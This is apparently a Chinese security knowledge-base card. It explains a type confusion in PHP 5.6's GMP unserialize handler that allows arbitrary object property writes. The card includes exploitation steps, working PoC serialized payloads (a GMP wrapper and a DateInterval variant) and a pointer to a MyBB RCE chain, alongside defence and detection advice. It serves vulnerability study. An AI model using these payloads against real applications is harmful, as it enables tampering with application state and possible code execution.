---
id: web-php-deserialization-gmp-unserialize-type-confusion-object-property-write
title: PHP GMP 反序列化类型混淆（PHP 5.6 < 5.6.30）：C:3:"GMP" 载荷把对象槽改成整数 ZVAL，经 Z_OBJ_P 选中对象库任意对象改写属性
type: scenario
domain: web
path: web/php/deserialization
technique: php-gmp-unserialize-type-confusion-object-store-property-write
tags:
- php
- deserialization
- type-confusion
- gmp
- object-store
- zend-engine
- php-5.6
- exploit-primitive
cve: []
severity: high
confidence: medium
affected_versions: PHP 5.6 < 5.6.30（原文标记）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1244
  verified_at: '2026-12-14T11:16:55+08:00'
  notes: 已对照原文核对：gmp_unserialize 未校验 *object 类型、Z_OBJ_P 以整数选中对象库槽位、zend_hash_copy 写属性，原文 PoC（stdClass aa/bb 被改写并新增属性）与 DateInterval 组合（PHP 5.6 <= 5.6.11）一致；affected_versions 按原文 PHP 5.6 < 5.6.30 设置，核对无误。本卡为原语，但同篇原文用 MyBB 链打通到 RCE（配套卡），非纯理论。
url: /docs/web/php/deserialization/web-php-deserialization-gmp-unserialize-type-confusion-object-property-write/
draft: false
kb_aliases:
- GMP 反序列化类型混淆
- gmp_unserialize
- C:3:"GMP"
- 对象库任意对象属性改写
- Z_OBJ_P 类型混淆
- DateInterval wakeup 组合
---

# 一句话结论

PHP 5.6.30 之前，GMP 扩展的 Serializable 反序列化处理器 `gmp_unserialize()` 在校验完内层数据后直接对 `*object` 调用 `zend_std_get_properties()`，没有确认 `*object` 仍是对象；精心构造的 `C:3:"GMP"` 载荷可以把对象库中该槽位的 zval 改成整数/bool 类型，随后 `Z_OBJ_P()` 把这个值当作对象指针（对象库句柄）解引用，`zend_hash_copy()` 就会把攻击者控制的数组写进对象库中任意对象的 properties，形成「任意对象任意属性写」的原语。

# 原理

- **处理器流程**：`gmp_unserialize(zval **object, ...)` 先 `ALLOC_INIT_ZVAL(zv_ptr)`，再 `php_var_unserialize(&zv_ptr, ...)` 解析内层数据，要求结果是数组（`Z_TYPE_P(zv_ptr) != IS_ARRAY` 则抛异常）；数组非空时执行 `zend_hash_copy(zend_std_get_properties(*object TSRMLS_CC), Z_ARRVAL_P(zv_ptr), ...)`，把「属性数组」复制进对象。
- **类型混淆点**：`*object` 是对象库中该 GMP 对象的槽位 zval。构造的内层序列化数据（如 `s:1:"1";a:3:{...}`）能让这个槽位 zval 在解析过程中变成整数或 bool 类型；而 `zend_std_get_properties()` 只做 `zobj = Z_OBJ_P(object); if (!zobj->properties) rebuild_object_properties(zobj);`，不检查 zval 类型。
- **为什么能命中任意对象**：`Z_OBJ_P` 直接把 zval 的整数值解释为 `zend_object*`（在 PHP 5 的对象库机制下等价于对象库索引），于是选择的是对象库中另一个已存在对象，而不是当前 GMP 对象。攻击者用整数指定目标对象槽位后，`zend_hash_copy` 即把攻击者数组中的键值写入该对象的 properties。
- **危害**：可改写同一请求生命周期内任意已创建对象的属性（如模板缓存、配置、数据库对象字段），把「反序列化数据」升级为对应用内部状态的任意写，进而组合出 XSS、SQL 注入、RCE 等后果。
- **版本边界**：GMP 处理器缺陷本身在 PHP 5.6.30 修复；下面的 DateInterval 组合变体还要求 PHP 5.6 <= 5.6.11。

# 触发条件

- PHP 5.6 < 5.6.30，且启用了 GMP 扩展（ext/gmp）。
- 应用把攻击者可控数据交给 `unserialize()`（cookie、参数、缓存等），允许出现 `C:3:"GMP":...` 形式的 Serializable 载荷。
- 攻击者能预判目标对象在对象库中的槽位/索引（同一请求中对象创建顺序固定，或通过反复尝试）。
- 目标对象的属性被应用逻辑信任（如模板内容、配置项），才能把属性写升级为实际危害。

# 利用步骤

1. 构造内层数据：第一段用于改写对象槽 zval（如 `s:1:"1"`），随后跟要写入的「属性数组」`a:N:{键;值;...}`。
2. 外层用 `C:3:"GMP":<内层长度>:{<内层>}` 包装，再嵌入应用的反序列化入口（可放在数组元素中，如 `a:1:{i:0;C:3:"GMP":...}`）。
3. 提交后，`gmp_unserialize` 把属性数组复制进对象库中由整数选中的对象；用 `var_dump` 观察目标对象属性被改写。
4. 在真实应用中，把目标对象的槽位换成有价值的对象（模板、配置等），写入恶意属性值，再由应用后续逻辑触发。

# PoC

原文验证 PoC（改写预先创建的 stdClass 的属性）：

```php
<?php
class obj
{
    var $ryat;
    function __wakeup() { $this->ryat = 1; }
}

$obj = new stdClass;
$obj->aa = 1;
$obj->bb = 2;

$inner = 's:1:"1";a:3:{s:2:"aa";s:2:"hi";s:2:"bb";s:2:"hi";i:0;O:3:"obj":1:{s:4:"ryat";R:2;}}';
$exploit = 'a:1:{i:0;C:3:"GMP":'.strlen($inner).':{'.$inner.'}}';
$x = unserialize($exploit);
var_dump($obj);
?>
```

原文实测结果：`$obj` 的 `aa`、`bb` 从 int 变为字符串 `"hi"`，并被新增属性 `0`（对象 obj，`ryat` 为引用 int(1)），证明属性被写入了另一个对象。

# 变体与关联

- **DateInterval 组合（PHP 5.6 <= 5.6.11）**：`DateInterval::__wakeup()` 使用 `convert_to_long()` 并重新分配属性，可借 `gmp_cast_object()` 把 GMP 对象转成任意整数 ZVAL，从而精确指定对象库索引：
  ```php
  var_dump(unserialize('a:2:{i:0;C:3:"GMP":17:{s:4:"1234";a:0:{}}i:1;O:12:"DateInterval":1:{s:1:"y";R:2;}}'));
  ```
- **自定义 `__wakeup` 变体**：`$this->ryat = (int) $this->ryat;` 这类强转同样能触发 GMP 的 cast 处理器。
- **真实应用链**：MyBB <= 1.8.3 把该原语用于 Cookie 反序列化，改写模板对象缓存后经 `eval()` 注入代码（[[web-php-deserialization-mybb-cookie-forumread-gmp-template-eval-rce]]）。
- **关联**：其他 PHP 反序列化引擎级缺陷/魔术方法绕过卡（如 `__wakeup` 绕过、属性注入）可对照；本卡是「对象库任意对象属性写」原语，不是单一 CVE 链。

# 检测与防御

- 防御：升级 PHP 到 5.6.30 及以后；不使用 GMP 时禁用 `ext/gmp`；避免对不可信数据调用 `unserialize()`，改用 `json_decode()` 等无对象构造的格式；对必须反序列化的数据做签名与白名单。
- 检测：静态/流量层匹配 `C:3:"GMP"`、`DateInterval` 与 `unserialize` 组合；监控请求中出现异常 Serializable 载荷。
- 分析：复现时用 `var_dump` 观察对象库中目标对象属性变化；不同 PHP 小版本的处理器实现与对象库行为可能不同，需按实测调整槽位。
